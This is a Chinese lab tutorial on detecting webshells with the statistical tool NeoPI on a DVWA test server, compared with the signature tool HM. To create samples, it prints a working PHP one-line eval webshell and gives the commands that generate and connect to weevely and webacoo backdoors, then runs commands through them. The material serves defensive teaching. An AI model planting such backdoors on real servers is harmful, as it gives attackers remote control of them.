---
title: "使用 NeoPI 检查 WebShell"
date: 2026-09-06T09:00:00+08:00
categories: ["应急响应"]
tags: ["WebShell", "NeoPI", "检测"]
description: "使用 NeoPI 的统计检测方法识别经过混淆或加密的 WebShell 文件。"
---

## 【实验目的】

使用NeoPI对黑客上传的webshell进行检测，查找webshell并进行清理。

## 【知识点】

### 1. NeoPI是什么

NeoPI是一个由Python所编写的脚本，它使用多种统计方法来检测存在于文本及脚本文件中的、经过伪装处理或加密过的内容。NeoPI的预期目的是帮助定位网页shell的隐藏代码标识。NeoPI在发展方面的重心在于创造一套可与其它现有检测方案（例如Linux恶意软件检测或传统的基于签名认证/密钥信息的检索手段）共同作用的强大工具。
NeoPI是一款独立的平台，能够在安装了Python 2.6的任何操作系统平台上运行。要运行这套脚本的用户，首先需要获得读取计算机中所有文件的权限，这样该工具才能进行全盘扫描。
NeoPI将对整个文件系统由基层目录开始进行循环扫描，并按照一系列检测结果对文件进行评估分类。这种分类能够帮助我们识别哪些文件有较高的机率可能已经被经过加密的网页shell所入侵。它同时还提供了一种称为"总体"评分的系统，可以由单独的检测做出个别的文件分类。

### 2. NeoPI统计方法

NeoPI利用以下几种不同的统计方法，来尝试判断对象文件中包含恶意代码的可能性。

1. 最长的字符串(LongestWord)：最长的字符串指的是该种检测手段将文件中长度最长且不间断的字符串作为判断标识。由于典型的文本及脚本文件，其内容在字符串的长度方面普遍较短，因此找出那些反常的长串字符可能有助于识别该文件中是否存在恶意代码。
2. 熵(Entropy)：熵是一种用来衡量及描述某值在不确定性方面所表现出来的强度的概念。熵测量在识别加密型网页shell方面功效卓著，因为加密过程往往会使对象文本字符串的熵值大幅提升。
3. 恶意代码签名特征(SignatureNasty)：统计代码中包含的恶意代码片段个数。
4. 重合指数（Indexof Coincidence）：也叫巧合指数（简称I.C.）是指一种用来对文本进行加密分析或自然语言分析的技术指标。它可以计算某个所有字母的出现机率相对平均的文本中，其字母组合的出现情况。
5. 压缩(Compression)：对比文件的压缩比，Webshell文件压缩比通常比正常文件低。

## 【实验原理】

NeoPI是一个由Python所编写的脚本，它使用多种统计方法来检测存在于文本及脚本文件中的经过伪装处理或加密过的内容，比如统计最长字符串、统计巧合指数等方式，去查杀变形木马。NeoPI不同于基于特征库检测工具，有些恶意文件通过特征库方法是可以检测到，但是NeoPI工具却发现不了，通常结合依据特征库检测工具如HM、D盾等工具使用。

## 【软件工具】

- 服务器：kali2020一台；
- 软件：NeoPI工具、HM工具、Webacoo工具、Weevely工具。

## 【实验目标】

掌握NeoPI对WebShell进行检测原理和工具基本使用。

## 【实验步骤】

### 1.生成测试后门

（1）打开浏览器输入：http://10.0.0.50访问DVWA网站，该网站文件存储在/var/www/html/DVWA-master/目录下。

![使用 NeoPI 检查 WebShell：1.生成测试后门 配图 1](/images/emergency/em-9183e07684ee.webp)

（2）在网站目录下。存在一个shell目录，该目录下存放了黑客留下的webshell一句木马文件yjh.php。内容：

```
<?php @eval($_POST['cmd']);?>
```

![使用 NeoPI 检查 WebShell：1.生成测试后门 配图 2](/images/emergency/em-a6da9a4a5766.webp)

（3）测试黑客留下的webshell后门是否可用，使用中国蚁剑进行测试。cd /root/Desktop/AntSword目录。执行./AntSword启动中国蚁剑。

![使用 NeoPI 检查 WebShell：1.生成测试后门 配图 3](/images/emergency/em-155ad2c4a5be.webp)

（4）添加shell 为http://10.0.0.50/shell/yjh.php 密码：cmd。保存并验证一句话木马可用。

![使用 NeoPI 检查 WebShell：1.生成测试后门 配图 4](/images/emergency/em-7b522ae13e64.webp)
![使用 NeoPI 检查 WebShell：1.生成测试后门 配图 5](/images/emergency/em-f04507273de9.webp)

（5）使用weevely后门生成工具生成一个weevely.php文件，连接密码为cmd。生成到/var/www/html/DVWA-master/shell目录下。执行命令：weevely generate cmd /var/www/html/DVWA-master/shell/weevely.php

> generate：创建后门文件
> cmd：连接后门文件使用的密码

![使用 NeoPI 检查 WebShell：1.生成测试后门 配图 6](/images/emergency/em-d114185b4c3a.webp)

（6）测试weevely.php后门文件是否可用。执行命令：weevely http://10.0.0.50/shell/weevely.php cmd 连接后，执行ifconfig命令，如果显示网卡信息说明后门程序可用。

![使用 NeoPI 检查 WebShell：1.生成测试后门 配图 7](/images/emergency/em-3d58ec30a158.webp)

（7）查看weevely.php文件，文件内容是经过代码混淆加密后的不可直接阅读文件。

![使用 NeoPI 检查 WebShell：1.生成测试后门 配图 8](/images/emergency/em-98fe6be34a7b.webp)

（8）使用webacoo生成一个后门文件为webacoo.php文件，并保存至/var/www/html/DVWA-master/shell目录下。执行命令：webacoo –g –o /var/www/html/DVWA-master/shell/webacoo.php 参数-g 创建后门文件，-o将文件输出到指定位置。

![使用 NeoPI 检查 WebShell：1.生成测试后门 配图 9](/images/emergency/em-ee7d05bd16a8.webp)

（9）测试webacoo.php后门文件是否可用。执行命令：webacoo –t –u http://10.0.0.50/shell/webacoo.php 连接后，执行ifconfig命令，如果显示网卡信息说明后门程序可用。

![使用 NeoPI 检查 WebShell：1.生成测试后门 配图 10](/images/emergency/em-7edfed6f0845.webp)

（10）查看webacoo.php文件，文件内容是经过代码混淆加密后的不可直接阅读文件。

![使用 NeoPI 检查 WebShell：1.生成测试后门 配图 11](/images/emergency/em-c892ec9bf11a.webp)

### 2. 使用Neopi检测webshell

（1）进入/opt/NeoPI-master目录。执行命令：./neopi.py –h可查看到neopi的参数帮助信息。所有参数并不是经常使用，有些参数工具未完善。根据安全工程师的经验，经常使用的参数有-a、-c、-A。

> -a ：运用所有方法进行测试包括（熵、最长单词、重合指数、恶意代码签名特征）
> -c：创建扫描结果csv文件
> -A： 自动运行一个自动生成的正则表达式，其中包含许多常见的 Web 应用程序文件扩展名
> -l：设置为只运行最长的单词测试
> -i：设置此标志以仅运行重合索引测试。

![使用 NeoPI 检查 WebShell：2. 使用Neopi检测webshell 配图 12](/images/emergency/em-21815cf1215e.webp)

（2）使用NeoPI工具对/var/www/html/DVWA-master/shell目录进行webshell后门文件扫描。执行命令：./neopi.py –c result.csv –a –A /var/www/html/DVWA-master/shell/

![使用 NeoPI 检查 WebShell：2. 使用Neopi检测webshell 配图 13](/images/emergency/em-b0aeb045a270.webp)

（3）通过使用NeoPI工具对shell目录的扫描，发现了weevely.php和webacoo.php两个文件为可疑后门程序。但是通过前面3个测试，在shell目录下存在3个后门程序分别为：yjh.php、weevely.php和webacoo.php。那么最简单yjh.php文件在NeoPI工具扫描时却没有发现。
（4）使用HM工具对shell目录进行扫描，结果发现yjh.php文件，其他的两个文件却没有发现。执行命令：./hm scan /var/www/html/DVWA-master/shell 。然后执行：cat result.csv文件。

![使用 NeoPI 检查 WebShell：2. 使用Neopi检测webshell 配图 14](/images/emergency/em-8ee51a8b5320.webp)
![使用 NeoPI 检查 WebShell：2. 使用Neopi检测webshell 配图 15](/images/emergency/em-877fbaf8fcd0.webp)

（5）NeoPi的检测重心在于识别混淆代码，它常常在识别模糊代码或者混淆编排的木马方面表现良好，但是也依赖于检测阈值的选取。同时，NeoPi的检测机制对未经模糊处理的代码检测能力较弱。在实际工作中，多种工具要结合使用。

## 【实验结果】

NeoPI工具可以检测经过代码混淆后的webshell后门程序。但针对明文功能简单的一句话木马的检测能力很弱，甚至不能检出。所以依靠统计学的后门检测和依靠特征库的后门检测程序也结合使用。

## 【实验思考】

NeoPI是根据统计学检测WebShell后门工具，测试的结果是有概率的，不是很准确的，那么这种工具还有存在的必要吗？
